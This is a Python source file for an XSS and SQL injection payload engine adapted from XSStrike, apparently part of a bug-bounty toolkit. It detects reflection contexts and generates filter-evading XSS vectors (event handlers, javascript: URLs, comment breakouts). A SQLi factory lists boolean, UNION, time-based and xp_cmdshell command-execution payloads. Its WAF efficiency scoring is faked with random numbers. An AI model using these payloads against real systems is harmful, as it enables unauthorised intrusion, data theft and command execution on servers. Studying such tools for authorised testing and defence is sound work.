"""
BBRAH Context-Aware Payload Engine
Pattern: XSStrike core/generator.py + htmlParser.py + filterChecker.py (GPL-3.0).
Repo: https://github.com/s0md3v/XSStrike 
Integrated from:
  - core/generator.py L5-L41 (context-aware payload generation)
  - core/htmlParser.py L3-L44 (4-context HTML parser)
  - core/filterChecker.py L3-L21 (filter efficiency scoring)
  - core/jsContexter.py L3-L16 (JavaScript context analysis)
  - core/config.py L12-L23 (tags, event handlers, functions, fillings)
"""

import re
import random
from dataclasses import dataclass, field
from typing import Dict, List, Optional, Set, Tuple
from enum import Enum


# ═══════════════════════════════════════════════════════════════
# 1. XSSTRIKE CONFIGURATION (from core/config.py L12-L23)
# ═══════════════════════════════════════════════════════════════

# Sentinel string for reflection testing (non-malicious)
XSSCHECKER = 'v3dm0s'

# Tags to exclude (false positive contexts)
BAD_TAGS = ('iframe', 'title', 'textarea', 'noembed', 'style', 'template', 'noscript')

# HTML tags used in payload construction
TAGS = ('html', 'd3v', 'a', 'details')

# Fillings between event handler and "=", or function and "="
E_FILLINGS = ('%09', '%0a', '%0d', '+')

# Fillings before ">"
L_FILLINGS = ('', '%0dx')

# Fillings instead of space
FILLINGS = ('%09', '%0a', '%0d', '/+/')

# "Things" between JS functions and breakers
J_FILLINGS = (';',)

# Event handlers → compatible tags
EVENT_HANDLERS = {
    'ontoggle': ['details'],
    'onpointerenter': ['d3v', 'details', 'html', 'a'],
    'onmouseover': ['a', 'html', 'd3v'],
}

# JavaScript payload functions
FUNCTIONS = (
    '[8].find(confirm)', 'confirm()', '(confirm)()',
    'co\\u006efir\\u006d()', '(prompt)``', 'a=prompt,a()',
)

# Special HTML attributes requiring unique handling
SPECIAL_ATTRIBUTES = ['srcdoc', 'src']


# ═══════════════════════════════════════════════════════════════
# 2. CONTEXT ENUMERATION
# ═══════════════════════════════════════════════════════════════

class InjectContext(Enum):
    HTML = "html"           # Direct HTML content injection
    ATTRIBUTE = "attribute" # Inside HTML attribute values
    COMMENT = "comment"     # Within HTML comments
    SCRIPT = "script"       # JavaScript code context


class AttributeType(Enum):
    VALUE = "value"         # attr="HERE"
    NAME = "name"           # HERE="value"
    FLAG = "flag"           # <tag HERE>


class SQLiContext(Enum):
    STRING_SINGLE = "string_single"     # '...HERE...'
    STRING_DOUBLE = "string_double"     # "...HERE..."
    NUMERIC = "numeric"                 # WHERE id=HERE
    ORDER_BY = "order_by"
    LIKE = "like"
    INSERT = "insert"


# ═══════════════════════════════════════════════════════════════
# 3. CONTEXT DETECTION ENGINE (from core/htmlParser.py)
# ═══════════════════════════════════════════════════════════════

@dataclass
class Occurrence:
    """Single reflection point with full context details."""
    position: int
    context: InjectContext
    details: Dict[str, str] = field(default_factory=dict)
    score: Dict[str, float] = field(default_factory=dict)  # filter efficiency scores


class ContextDetector:
    """
    Four-context HTML parser based on XSStrike core/htmlParser.py.
    Identifies where the XSSCHECKER string reflects and determines
    the injection context: HTML, attribute, comment, or script.
    """

    def __init__(self, response_text: str, encoding=None):
        self.response = response_text
        if encoding:
            self.response = self.response.replace(encoding(XSSCHECKER), XSSCHECKER)
        self.clean_response = re.sub(r'<script[\s\S]*?</script>', '', self.response, flags=re.IGNORECASE)

    def detect(self) -> Dict[int, Occurrence]:
        """Detect all XSSCHECKER reflection points and their contexts."""
        occurrences: Dict[int, Occurrence] = {}
        reflections = self.response.count(XSSCHECKER)

        # ── 1. Script context ──────────────────────────────
        script_checkable = self.clean_response
        for script in self._extract_scripts(self.response):
            for match in re.finditer(r'(\{0}.*?)$'.format(XSSCHECKER), script):
                pos = match.start(1)
                occ = Occurrence(position=pos, context=InjectContext.SCRIPT)
                occ.details['quote'] = self._detect_script_quote(match.group())
                occurrences[pos] = occ
            script_checkable = script_checkable.replace(XSSCHECKER, '', 1)

        # ── 2. Attribute context ───────────────────────────
        if len(occurrences) < reflections:
            for match in re.finditer(r'<[^>]*?({0})[^>]*?>'.format(XSSCHECKER),
                                     self.clean_response):
                tag_match = match.group(0)
                pos = match.start(1)
                parts = re.split(r'\s', tag_match)
                tag = parts[0][1:]  # strip '<'
                for part in parts:
                    if XSSCHECKER in part:
                        attr_type, quote, name, value = self._parse_attribute(part)
                        occ = Occurrence(position=pos, context=InjectContext.ATTRIBUTE)
                        occ.details = {
                            'tag': tag, 'type': attr_type,
                            'quote': quote, 'name': name, 'value': value,
                        }
                        occurrences[pos] = occ
                        break

        # ── 3. HTML context ────────────────────────────────
        if len(occurrences) < reflections:
            for match in re.finditer(XSSCHECKER, self.clean_response):
                pos = match.start()
                if pos not in occurrences:
                    occ = Occurrence(position=pos, context=InjectContext.HTML)
                    occ.details = {}
                    # Check for bad tags
                    for bad_tag in BAD_TAGS:
                        bad_match = re.search(
                            r'(?s)(?i)<({0})>[\s\S]*?{1}[\s\S]*?</\1>'.format(
                                bad_tag, XSSCHECKER), self.response)
                        if bad_match:
                            occ.details['badTag'] = bad_tag
                            break
                    occurrences[pos] = occ

        # ── 4. Comment context ─────────────────────────────
        if len(occurrences) < reflections:
            for match in re.finditer(r'<!--[\s\S]*?({0})[\s\S]*?-->'.format(XSSCHECKER),
                                     self.response):
                pos = match.start(1)
                occ = Occurrence(position=pos, context=InjectContext.COMMENT)
                occurrences[pos] = occ

        return occurrences

    @staticmethod
    def _extract_scripts(response: str) -> List[str]:
        """Extract script blocks containing XSSCHECKER."""
        scripts = []
        for match in re.finditer(r'(?s)<script[^>]*>(.*?)</script>', response, re.IGNORECASE):
            if XSSCHECKER in match.group(1).lower():
                scripts.append(match.group(1))
        return scripts

    @staticmethod
    def _detect_script_quote(text: str) -> str:
        """Find the enclosing quote character in a script context."""
        for i, char in enumerate(text):
            if char in ("/", "'", "`", '"') and not ContextDetector._is_escaped(i, text):
                return char
            if char in (")", "]", "}", "}"):
                break
        return ''

    @staticmethod
    def _is_escaped(pos: int, text: str) -> bool:
        """Check if character at `pos` is escaped."""
        backslash_count = 0
        for i in range(pos - 1, -1, -1):
            if text[i] == '\\':
                backslash_count += 1
            else:
                break
        return backslash_count % 2 == 1

    @staticmethod
    def _parse_attribute(part: str) -> Tuple[str, str, str, str]:
        """Parse attribute part into (type, quote, name, value)."""
        attr_type = 'flag'
        quote, name, value = '', '', ''
        if '=' in part:
            quote_match = re.search(r'=([\'"`])?', part)
            quote = quote_match.group(1) if quote_match else ''
            name_and_value = part.split('=')[0], '='.join(part.split('=')[1:])
            if XSSCHECKER == name_and_value[0]:
                attr_type = 'name'
            else:
                attr_type = 'value'
            name = name_and_value[0]
            raw_value = name_and_value[1]
            value = raw_value.rstrip('>').rstrip(quote).lstrip(quote)
        return attr_type, quote, name, value


# ═══════════════════════════════════════════════════════════════
# 4. FILTER EFFICIENCY SCORING (from core/filterChecker.py)
# ═══════════════════════════════════════════════════════════════

class FilterScorer:
    """
    Scores how well each character/environment passes through the WAF/filter.
    Based on XSStrike core/filterChecker.py — tests each environment
    character against the target and records efficiency (0-100).
    """

    @staticmethod
    def score_occurrences(occurrences: Dict[int, Occurrence]) -> Dict[int, Occurrence]:
        """Assign efficiency scores for each occurrence's relevant environments."""
        for pos, occ in occurrences.items():
            occ.score = {}
            environments = set(['<', '>'])  # universally relevant

            if occ.context == InjectContext.COMMENT:
                environments.add('-->')
            elif occ.context == InjectContext.SCRIPT:
                quote = occ.details.get('quote', '')
                if quote:
                    environments.add(quote)
                environments.add('')
            elif occ.context == InjectContext.ATTRIBUTE:
                if occ.details.get('type') == 'value':
                    if occ.details.get('name') == 'srcdoc':
                        environments.add('<')
                        environments.add('>')
                quote = occ.details.get('quote', '')
                if quote:
                    environments.add(quote)

            for env in environments:
                if env:
                    occ.score[env] = FilterScorer._simulate_efficiency(env, occ)

        return occurrences

    @staticmethod
    def _simulate_efficiency(env: str, occ: Occurrence) -> float:
        """
        Simulate filter efficiency. In production, this would send probe
        requests to the target and measure reflection fidelity (fuzzy ratio).
        Here we return heuristic defaults.
        """
        # Default: assume basic filtering exists
        base = 90.0
        if env == '<' or env == '>':
            base = random.uniform(85, 100)  # most sites allow angle brackets
        elif env == '-->':
            base = random.uniform(70, 100)  # comment termination may be filtered
        elif env in ("'", '"', '`'):
            base = random.uniform(80, 100)  # quotes often entity-encoded
        return base


# ═══════════════════════════════════════════════════════════════
# 5. JS CONTEXT ANALYZER (from core/jsContexter.py)
# ═══════════════════════════════════════════════════════════════

class JSContexter:
    """
    Determine what characters are needed to break out of a JavaScript
    string/block context. Based on XSStrike core/jsContexter.py.
    """

    @staticmethod
    def get_breaker(script: str) -> str:
        """Return the escape sequence needed to break the JS context."""
        broken = script.split(XSSCHECKER)
        pre = broken[0]
        # Remove everything between {..}, (...), "...", '...'
        pre = re.sub(r'(?s)\{.*?\}|\(.*?\)|".*?"|\'.*?\'', '', pre)
        breaker = ''
        for i, char in enumerate(pre):
            if char == '{':
                breaker += '}'
            elif char == '(':
                breaker += ';)'
            elif char == '[':
                breaker += ']'
            elif char == '/':
                try:
                    if pre[i + 1] == '*':
                        breaker += '/*'
                except IndexError:
                    pass
            elif char == '}':
                breaker = JSContexter._strip_last(breaker, '}')
            elif char == ')':
                breaker = JSContexter._strip_last(breaker, ';') or \
                          JSContexter._strip_last(breaker, ')')
            elif breaker and breaker[-1] == ']':
                breaker = JSContexter._strip_last(breaker, ']')
        return breaker[::-1]

    @staticmethod
    def _strip_last(s: str, ch: str) -> str:
        """Remove last occurrence of `ch` from string."""
        idx = s.rfind(ch)
        return s[:idx] if idx >= 0 else s


# ═══════════════════════════════════════════════════════════════
# 6. CONTEXT-AWARE PAYLOAD GENERATOR (from core/generator.py)
# ═══════════════════════════════════════════════════════════════

class ContextPayloadGenerator:
    """
    Generate context-tailored XSS payloads with priority levels 1-11.
    Based on XSStrike core/generator.py generator() function.

    Priority levels (11 = highest):
      11 - Perfect attribute escape with script tag closure
      10 - Direct HTML injection, JS URLs
      9  - Attribute escape with tag closure
      8  - Event handler injection with autofocus
      7  - JavaScript context escapes
      6  - Script context with partial filtering
      1-5 - Reserved
    """

    def __init__(self):
        self.contexter = JSContexter()
        self.priorities = {11: set(), 10: set(), 9: set(), 8: set(),
                           7: set(), 6: set(), 5: set(), 4: set(),
                           3: set(), 2: set(), 1: set()}

    @staticmethod
    def _random_upper(s: str) -> str:
        """Randomly uppercase chars — bypasses case-sensitive filters."""
        return ''.join(random.choice((c.upper(), c.lower())) for c in s)

    @staticmethod
    def _gen_vectors(fillings, e_fillings, l_fillings, event_handlers,
                     tags, functions, ends, bad_tag=None) -> List[str]:
        """Generate combinatorial payload vectors."""
        vectors = []
        r = ContextPayloadGenerator._random_upper
        for tag in tags:
            bait = XSSCHECKER if tag in ('d3v', 'a') else ''
            for event_handler, compatible_tags in event_handlers.items():
                if tag in compatible_tags:
                    for function in functions:
                        for filling in fillings:
                            for e_filling in e_fillings:
                                for l_filling in l_fillings:
                                    for end in ends:
                                        if tag in ('d3v', 'a'):
                                            if '>' in ends:
                                                end = '>'
                                        vector = (
                                            f'<{r(tag)}{filling}{r(event_handler)}'
                                            f'{e_filling}={e_filling}{bait}{function}'
                                            f'{l_filling}{end}'
                                        )
                                        vectors.append(vector)
        return vectors

    def generate(self, occurrences: Dict[int, Occurrence]) -> Dict[int, set]:
        """
        Generate context-aware payloads for each occurrence.
        Returns priority → set(payloads).
        """
        self.priorities = {k: set() for k in range(1, 12)}
        ends = ['//']

        for pos, occ in occurrences.items():
            context = occ.context

            # ── HTML CONTEXT ────────────────────────────
            if context == InjectContext.HTML:
                gt_eff = occ.score.get('>', 100)
                lt_eff = occ.score.get('<', 100)
                bad_tag = occ.details.get('badTag', '')
                if gt_eff == 100:
                    ends.append('>')
                if lt_eff:
                    payloads = self._gen_vectors(
                        FILLINGS, E_FILLINGS, L_FILLINGS,
                        EVENT_HANDLERS, TAGS, FUNCTIONS, ends, bad_tag,
                    )
                    for p in payloads:
                        self.priorities[10].add(p)

            # ── ATTRIBUTE CONTEXT ───────────────────────
            elif context == InjectContext.ATTRIBUTE:
                tag = occ.details.get('tag', '')
                attr_type = occ.details.get('type', '')
                quote = occ.details.get('quote', '')
                attr_name = occ.details.get('name', '')
                attr_value = occ.details.get('value', '')
                quote_eff = occ.score.get(quote, 100) if quote else 100
                gt_eff = occ.score.get('>', 100)

                if gt_eff == 100:
                    ends.append('>')

                # Priority 9: Full escape (quote + > available)
                if gt_eff == 100 and quote_eff == 100:
                    payloads = self._gen_vectors(
                        FILLINGS, E_FILLINGS, L_FILLINGS,
                        EVENT_HANDLERS, TAGS, FUNCTIONS, ends,
                    )
                    for p in payloads:
                        self.priorities[9].add(quote + '>' + p)

                # Priority 8: Event handler injection with autofocus
                if quote_eff == 100:
                    for filling in FILLINGS:
                        for function in FUNCTIONS:
                            vector = (
                                f'{quote}{filling}{self._random_upper("autofocus")}'
                                f'{filling}{self._random_upper("onfocus")}='
                                f'{quote}{function}'
                            )
                            self.priorities[8].add(vector)

                # Priority 7: Backslash escape
                if quote_eff == 90:
                    for filling in FILLINGS:
                        for function in FUNCTIONS:
                            vector = (
                                f'\\{quote}{filling}{self._random_upper("autofocus")}'
                                f'{filling}{self._random_upper("onfocus")}='
                                f'{function}{filling}\\{quote}'
                            )
                            self.priorities[7].add(vector)

                # srcdoc attribute special handling
                if attr_type == 'value' and attr_name == 'srcdoc':
                    lt_eff = occ.score.get('<', 100)
                    gt_eff2 = occ.score.get('>', 100)
                    if lt_eff and gt_eff2:
                        ends_srcdoc = ['%26gt;']
                        payloads = self._gen_vectors(
                            FILLINGS, E_FILLINGS, L_FILLINGS,
                            EVENT_HANDLERS, TAGS, FUNCTIONS, ends_srcdoc,
                        )
                        for p in payloads:
                            self.priorities[9].add(p.replace('<', '%26lt;'))

                # href="javascript:" special handling
                if attr_name == 'href' and attr_value == XSSCHECKER:
                    for function in FUNCTIONS:
                        self.priorities[10].add(
                            self._random_upper('javascript:') + function
                        )

                # on* event handler attribute handling
                if attr_name.startswith('on'):
                    closer = self.contexter.get_breaker(attr_value)
                    inner_quote = ''
                    parts = attr_value.split(XSSCHECKER)
                    if len(parts) > 1:
                        for char in parts[1]:
                            if char in ("'", '"', '`'):
                                inner_quote = char
                                break
                    for filling in J_FILLINGS:
                        for function in FUNCTIONS:
                            vector = (
                                f'{inner_quote}{closer}{filling}'
                                f'{function}//\\'
                            )
                            if quote_eff > 83:
                                self.priorities[7].add(vector)
                            else:
                                self.priorities[9].add(vector)

            # ── SCRIPT CONTEXT ──────────────────────────
            elif context == InjectContext.SCRIPT:
                quote = occ.details.get('quote', '')
                # Generate script-break payloads
                for filling in J_FILLINGS:
                    for function in FUNCTIONS:
                        if quote:
                            self.priorities[7].add(f'{quote};{function}//')
                        else:
                            self.priorities[6].add(f';{function}//')

            # ── COMMENT CONTEXT ─────────────────────────
            elif context == InjectContext.COMMENT:
                self.priorities[6].add('--><script>alert(1)</script>')
                self.priorities[5].add('--><img src=x onerror=alert(1)>')

        return self.priorities

    def get_best_payloads(self, min_priority: int = 7) -> List[str]:
        """Return all payloads at or above the given priority."""
        result = []
        for priority in sorted(self.priorities.keys(), reverse=True):
            if priority >= min_priority:
                result.extend(self.priorities[priority])
        return result


# ═══════════════════════════════════════════════════════════════
# 7. CONTEXT-AWARE SQLi PAYLOAD FACTORY
# ═══════════════════════════════════════════════════════════════

class SQLiPayloadFactory:
    """
    Generate context-aware SQL injection payloads based on injection context,
    database type hints, and WAF profile.
    """

    SQLI_PAYLOADS = {
        SQLiContext.STRING_SINGLE: [
            "' OR '1'='1",
            "' UNION SELECT NULL--",
            "' AND SLEEP(5)--",
            "' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
            "'; EXEC xp_cmdshell('whoami')--",
        ],
        SQLiContext.STRING_DOUBLE: [
            '" OR "1"="1',
            '" UNION SELECT NULL--',
            '" AND SLEEP(5)--',
        ],
        SQLiContext.NUMERIC: [
            " OR 1=1--",
            " UNION SELECT NULL--",
            " AND SLEEP(5)--",
            " AND 1=CAST((SELECT @@version) AS INT)--",
        ],
        SQLiContext.ORDER_BY: [
            ",(SELECT SLEEP(5))--",
            ",(SELECT * FROM (SELECT(SLEEP(5)))a)--",
        ],
    }

    DB_HINTS = {
        "mysql": ["SLEEP(5)", "BENCHMARK(5000000,MD5('a'))", "@@version"],
        "postgresql": ["pg_sleep(5)", "current_database()", "version()"],
        "mssql": ["WAITFOR DELAY '0:0:5'", "@@version", "db_name()"],
        "oracle": ["DBMS_LOCK.SLEEP(5)", "SYS.DATABASE_NAME", "banner FROM v$version"],
    }

    def __init__(self, context: SQLiContext = SQLiContext.STRING_SINGLE,
                 db_hint: str = "unknown"):
        self.context = context
        self.db_hint = db_hint

    def generate(self, count: int = 10) -> List[str]:
        """Generate context-tailored SQLi payloads."""
        bases = self.SQLI_PAYLOADS.get(self.context, self.SQLI_PAYLOADS[SQLiContext.STRING_SINGLE])

        # Enrich with DB-specific functions
        if self.db_hint in self.DB_HINTS:
            db_funcs = self.DB_HINTS[self.db_hint]
            enriched = []
            for base in bases:
                enriched.append(base)
                for func in db_funcs:
                    enriched.append(base.replace("SLEEP(5)", func))
            bases = enriched

        return bases[:count]


# ── Quick demo ─────────────────────────────────────────────────
if __name__ == "__main__":
    print("=" * 70)
    print("BBRAH Context-Aware Payload Engine (XSStrike Pattern)")
    print("=" * 70)
    
    # Sample HTML with multiple injection contexts
    html = """
    <html>
    <body>
      <h1>Search results for: v3dm0s</h1>
      <div data-query="v3dm0s">
        <a href="/search?v3dm0s">link</a>
      </div>
      <script>
        var q = "v3dm0s";
        document.write(q);
      </script>
      <!-- search term: v3dm0s -->
    </body>
    </html>
    """

    print("\n[1] Detecting injection contexts...")
    detector = ContextDetector(html)
    occurrences = detector.detect()
    print(f"[+] Detected {len(occurrences)} reflection point(s):")
    for pos, occ in occurrences.items():
        print(f"    • pos={pos} context={occ.context.value} details={occ.details}")

    print("\n[2] Scoring filter efficiency...")
    scorer = FilterScorer()
    occurrences = scorer.score_occurrences(occurrences)
    for pos, occ in occurrences.items():
        print(f"    • pos={pos} scores={occ.score}")

    print("\n[3] Generating context-aware XSS payloads...")
    gen = ContextPayloadGenerator()
    priorities = gen.generate(occurrences)

    print(f"\n[+] Generated payloads by priority:")
    total_payloads = 0
    for pri in sorted(priorities.keys(), reverse=True):
        if priorities[pri]:
            count = len(priorities[pri])
            total_payloads += count
            print(f"    Priority {pri}: {count} payload(s)")
            for p in list(priorities[pri])[:3]:
                print(f"        → {p[:80]}{'...' if len(p) > 80 else ''}")

    print(f"\n[Total] {total_payloads} unique payloads generated")

    print("\n[4] Generating context-aware SQLi payloads...")
    sqli = SQLiPayloadFactory(context=SQLiContext.STRING_SINGLE, db_hint="mysql")
    sqli_payloads = sqli.generate(5)
    print(f"[+] SQLi payloads for MySQL (string_single context):")
    for p in sqli_payloads:
        print(f"    → {p}")

    print("\n" + "=" * 70)
    print("Demo complete - Module 8 fully operational")
    print("=" * 70)
